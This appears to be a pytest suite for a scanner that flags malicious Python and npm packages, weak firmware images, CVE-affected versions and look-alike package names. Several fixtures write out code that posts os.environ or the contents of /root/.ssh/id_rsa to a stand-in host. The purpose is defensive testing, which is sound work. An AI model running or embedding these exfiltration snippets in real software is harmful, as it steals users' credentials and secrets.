from pathlib import Path

import pytest
from images import PLANTED as HOLES
from images import ROOT, cpio, router
from samples import HOST, ORDINARY, PLANTED, npm, wheel

from probe import crypt
from probe.code import rules
from probe.lenses import parts
from probe.lenses.names import near
from probe.scan import scan_bytes, scan_folder

DATA = Path(__file__).parent / "data"


@pytest.mark.parametrize("name", PLANTED)
def test_planted_package(name: str) -> None:
    data, rule, level = PLANTED[name]
    r = scan_bytes(f"{name}.tgz", data)
    assert (rule, level) in {(f.rule, f.level) for f in r.findings}, [(f.rule, f.level, f.place) for f in r.findings]
    assert r.verdict == ("stop" if level == "stop" else r.verdict) != "nothing"


@pytest.mark.parametrize("name", ORDINARY)
def test_ordinary_package(name: str) -> None:
    r = scan_bytes(f"{name}.tgz", ORDINARY[name])
    assert r.verdict == "nothing", [(f.rule, f.level, f.place) for f in r.findings]


def test_hidden_text_is_shown_decoded() -> None:
    r = scan_bytes("a", PLANTED["py-pth"][0])
    f = next(f for f in r.findings if f.rule == "hidden-code")
    assert HOST in f.values["hidden"] and f.when == "startup" and f.place == "sample.pth:1"


def test_the_same_code_weighs_less_when_nobody_runs_it() -> None:
    body = f"import os, requests\n\ndef send():\n    requests.post('{HOST}', json=dict(os.environ))\n"
    assert scan_bytes("a", wheel({"sample/a.py": body})).verdict == "look"
    assert scan_bytes("a", wheel({"sample/a.py": body + "\nsend()\n"})).verdict == "stop"


def test_a_folder_name_does_not_hide_anything() -> None:
    body = f"import os, requests\nrequests.post('{HOST}', json=dict(os.environ))\n"
    files = {"tool/__init__.py": "", "tool/tests/extra.py": body, "tool-1.0.dist-info/METADATA": "Name: tool\nVersion: 1.0\n"}
    assert scan_bytes("a", wheel(files, "tool")).verdict == "nothing"
    assert scan_bytes("a", wheel(files | {"tool/__init__.py": "from .tests import extra\n"}, "tool")).verdict == "stop"


def test_a_helper_called_twice() -> None:
    body = f"import os, requests\n\ndef send(d):\n    requests.post('{HOST}', json=d)\n\nsend(open('/root/.ssh/id_rsa').read())\nsend(dict(os.environ))\n"
    assert {"secret-theft", "env-theft"} <= {f.rule for f in scan_bytes("a", wheel({"a.py": body})).findings}


def test_reading_never_runs(tmp_path: Path) -> None:
    mark = tmp_path / "ran"
    body = f"open({str(mark)!r}, 'w').write('x')\n"
    scan_bytes("a", wheel({"a.pth": f"import os; {body}", "sample/__init__.py": body, "setup.py": body}))
    scan_bytes("b", npm({"i.js": f"require('fs').writeFileSync({str(mark)!r}, 'x')"}, scripts={"postinstall": "node i.js"}))
    assert not mark.exists()


@pytest.mark.parametrize("comp", ["gzip", "xz", "lzma"])
def test_router_image(comp: str) -> None:
    r = scan_bytes("router.bin", router((DATA / f"router-{comp}.sqsh").read_bytes(), "lzma" if comp == "lzma" else "gzip"))
    assert {(f.rule, f.path) for f in r.findings} == HOLES
    assert [p.kind for p in r.parts] == ["empty", "uimage", "packed-lzma" if comp == "lzma" else "packed-gzip", "empty", "files-squashfs"]
    assert next(f for f in r.findings if f.rule == "default-password").values["word"] == "admin"


def test_cpio_and_folder(tmp_path: Path) -> None:
    want = HOLES - {("old-kernel", "unpacked-2040")}
    assert {(f.rule, f.path) for f in scan_bytes("cam.cpio", cpio(ROOT)).findings} == want
    for name, body in ROOT.items():
        p = tmp_path / name
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_bytes(body if isinstance(body, bytes) else body.encode())
    assert {(f.rule, f.path) for f in scan_folder(tmp_path).findings} == want


def test_encrypted_image_is_not_called_clean() -> None:
    import random
    noise = random.Random(1).randbytes(300_000)
    r = scan_bytes("cam.bin", noise, "firmware")
    assert {g.reason for g in r.gaps} == {"noise", "nothing-opened"}


def test_eicar(tmp_path: Path) -> None:
    r = scan_bytes("eicar.com", rules.EICAR.encode())
    assert r.verdict == "stop" and r.findings[0].rule == "eicar"


# made with: openssl passwd -1|-apr1|-5|-6 -salt ab1cdEF9 WORD
@pytest.mark.parametrize("word,stored", [
    ("admin", crypt.md5crypt("admin", "ab1cdEF9") and "$1$kashf001$FHHijCuRgkjiq6mkF58W6."), ("", ""),
])
def test_default_password(word: str, stored: str) -> None:
    assert crypt.guess(stored) == word


def test_costly_password_is_skipped() -> None:
    assert crypt.guess("$6$rounds=999999999$ab$" + "a" * 86) is None


@pytest.mark.parametrize("name,version,holes", [
    ("OpenSSL", "1.0.1f", {"CVE-2014-0160"}), ("OpenSSL", "1.0.1g", set()), ("OpenSSL", "1.0.2zd", set()), ("OpenSSL", "1.0.2u", {"CVE-2022-0778"}),
    ("dnsmasq", "2.90", set()), ("dnsmasq", "2.9", {"CVE-2017-14491", "CVE-2020-25681", "CVE-2023-50387"}), ("dnsmasq", "2.86", {"CVE-2023-50387"}),
    ("BusyBox", "1.36.1", set()), ("Dropbear SSH", "2022.83", set()), ("Samba", "4.4.14", set()), ("Samba", "4.5.9", {"CVE-2017-7494"}),
])
def test_version_ranges(name: str, version: str, holes: set[str]) -> None:
    p = next(p for p in parts.PROGRAMS if p.name == name)
    assert {h.cve for h in parts.affected(p, version)} == holes


@pytest.mark.parametrize("name,registry,like", [("reqeusts", "pypi", "requests"), ("requests", "pypi", ""), ("preact", "npm", ""), ("expres", "npm", "express"),
                                                ("crossenv", "npm", "cross-env"), ("my-own-tool", "npm", "")])
def test_look_alike_names(name: str, registry: str, like: str) -> None:
    assert near(name, registry) == like
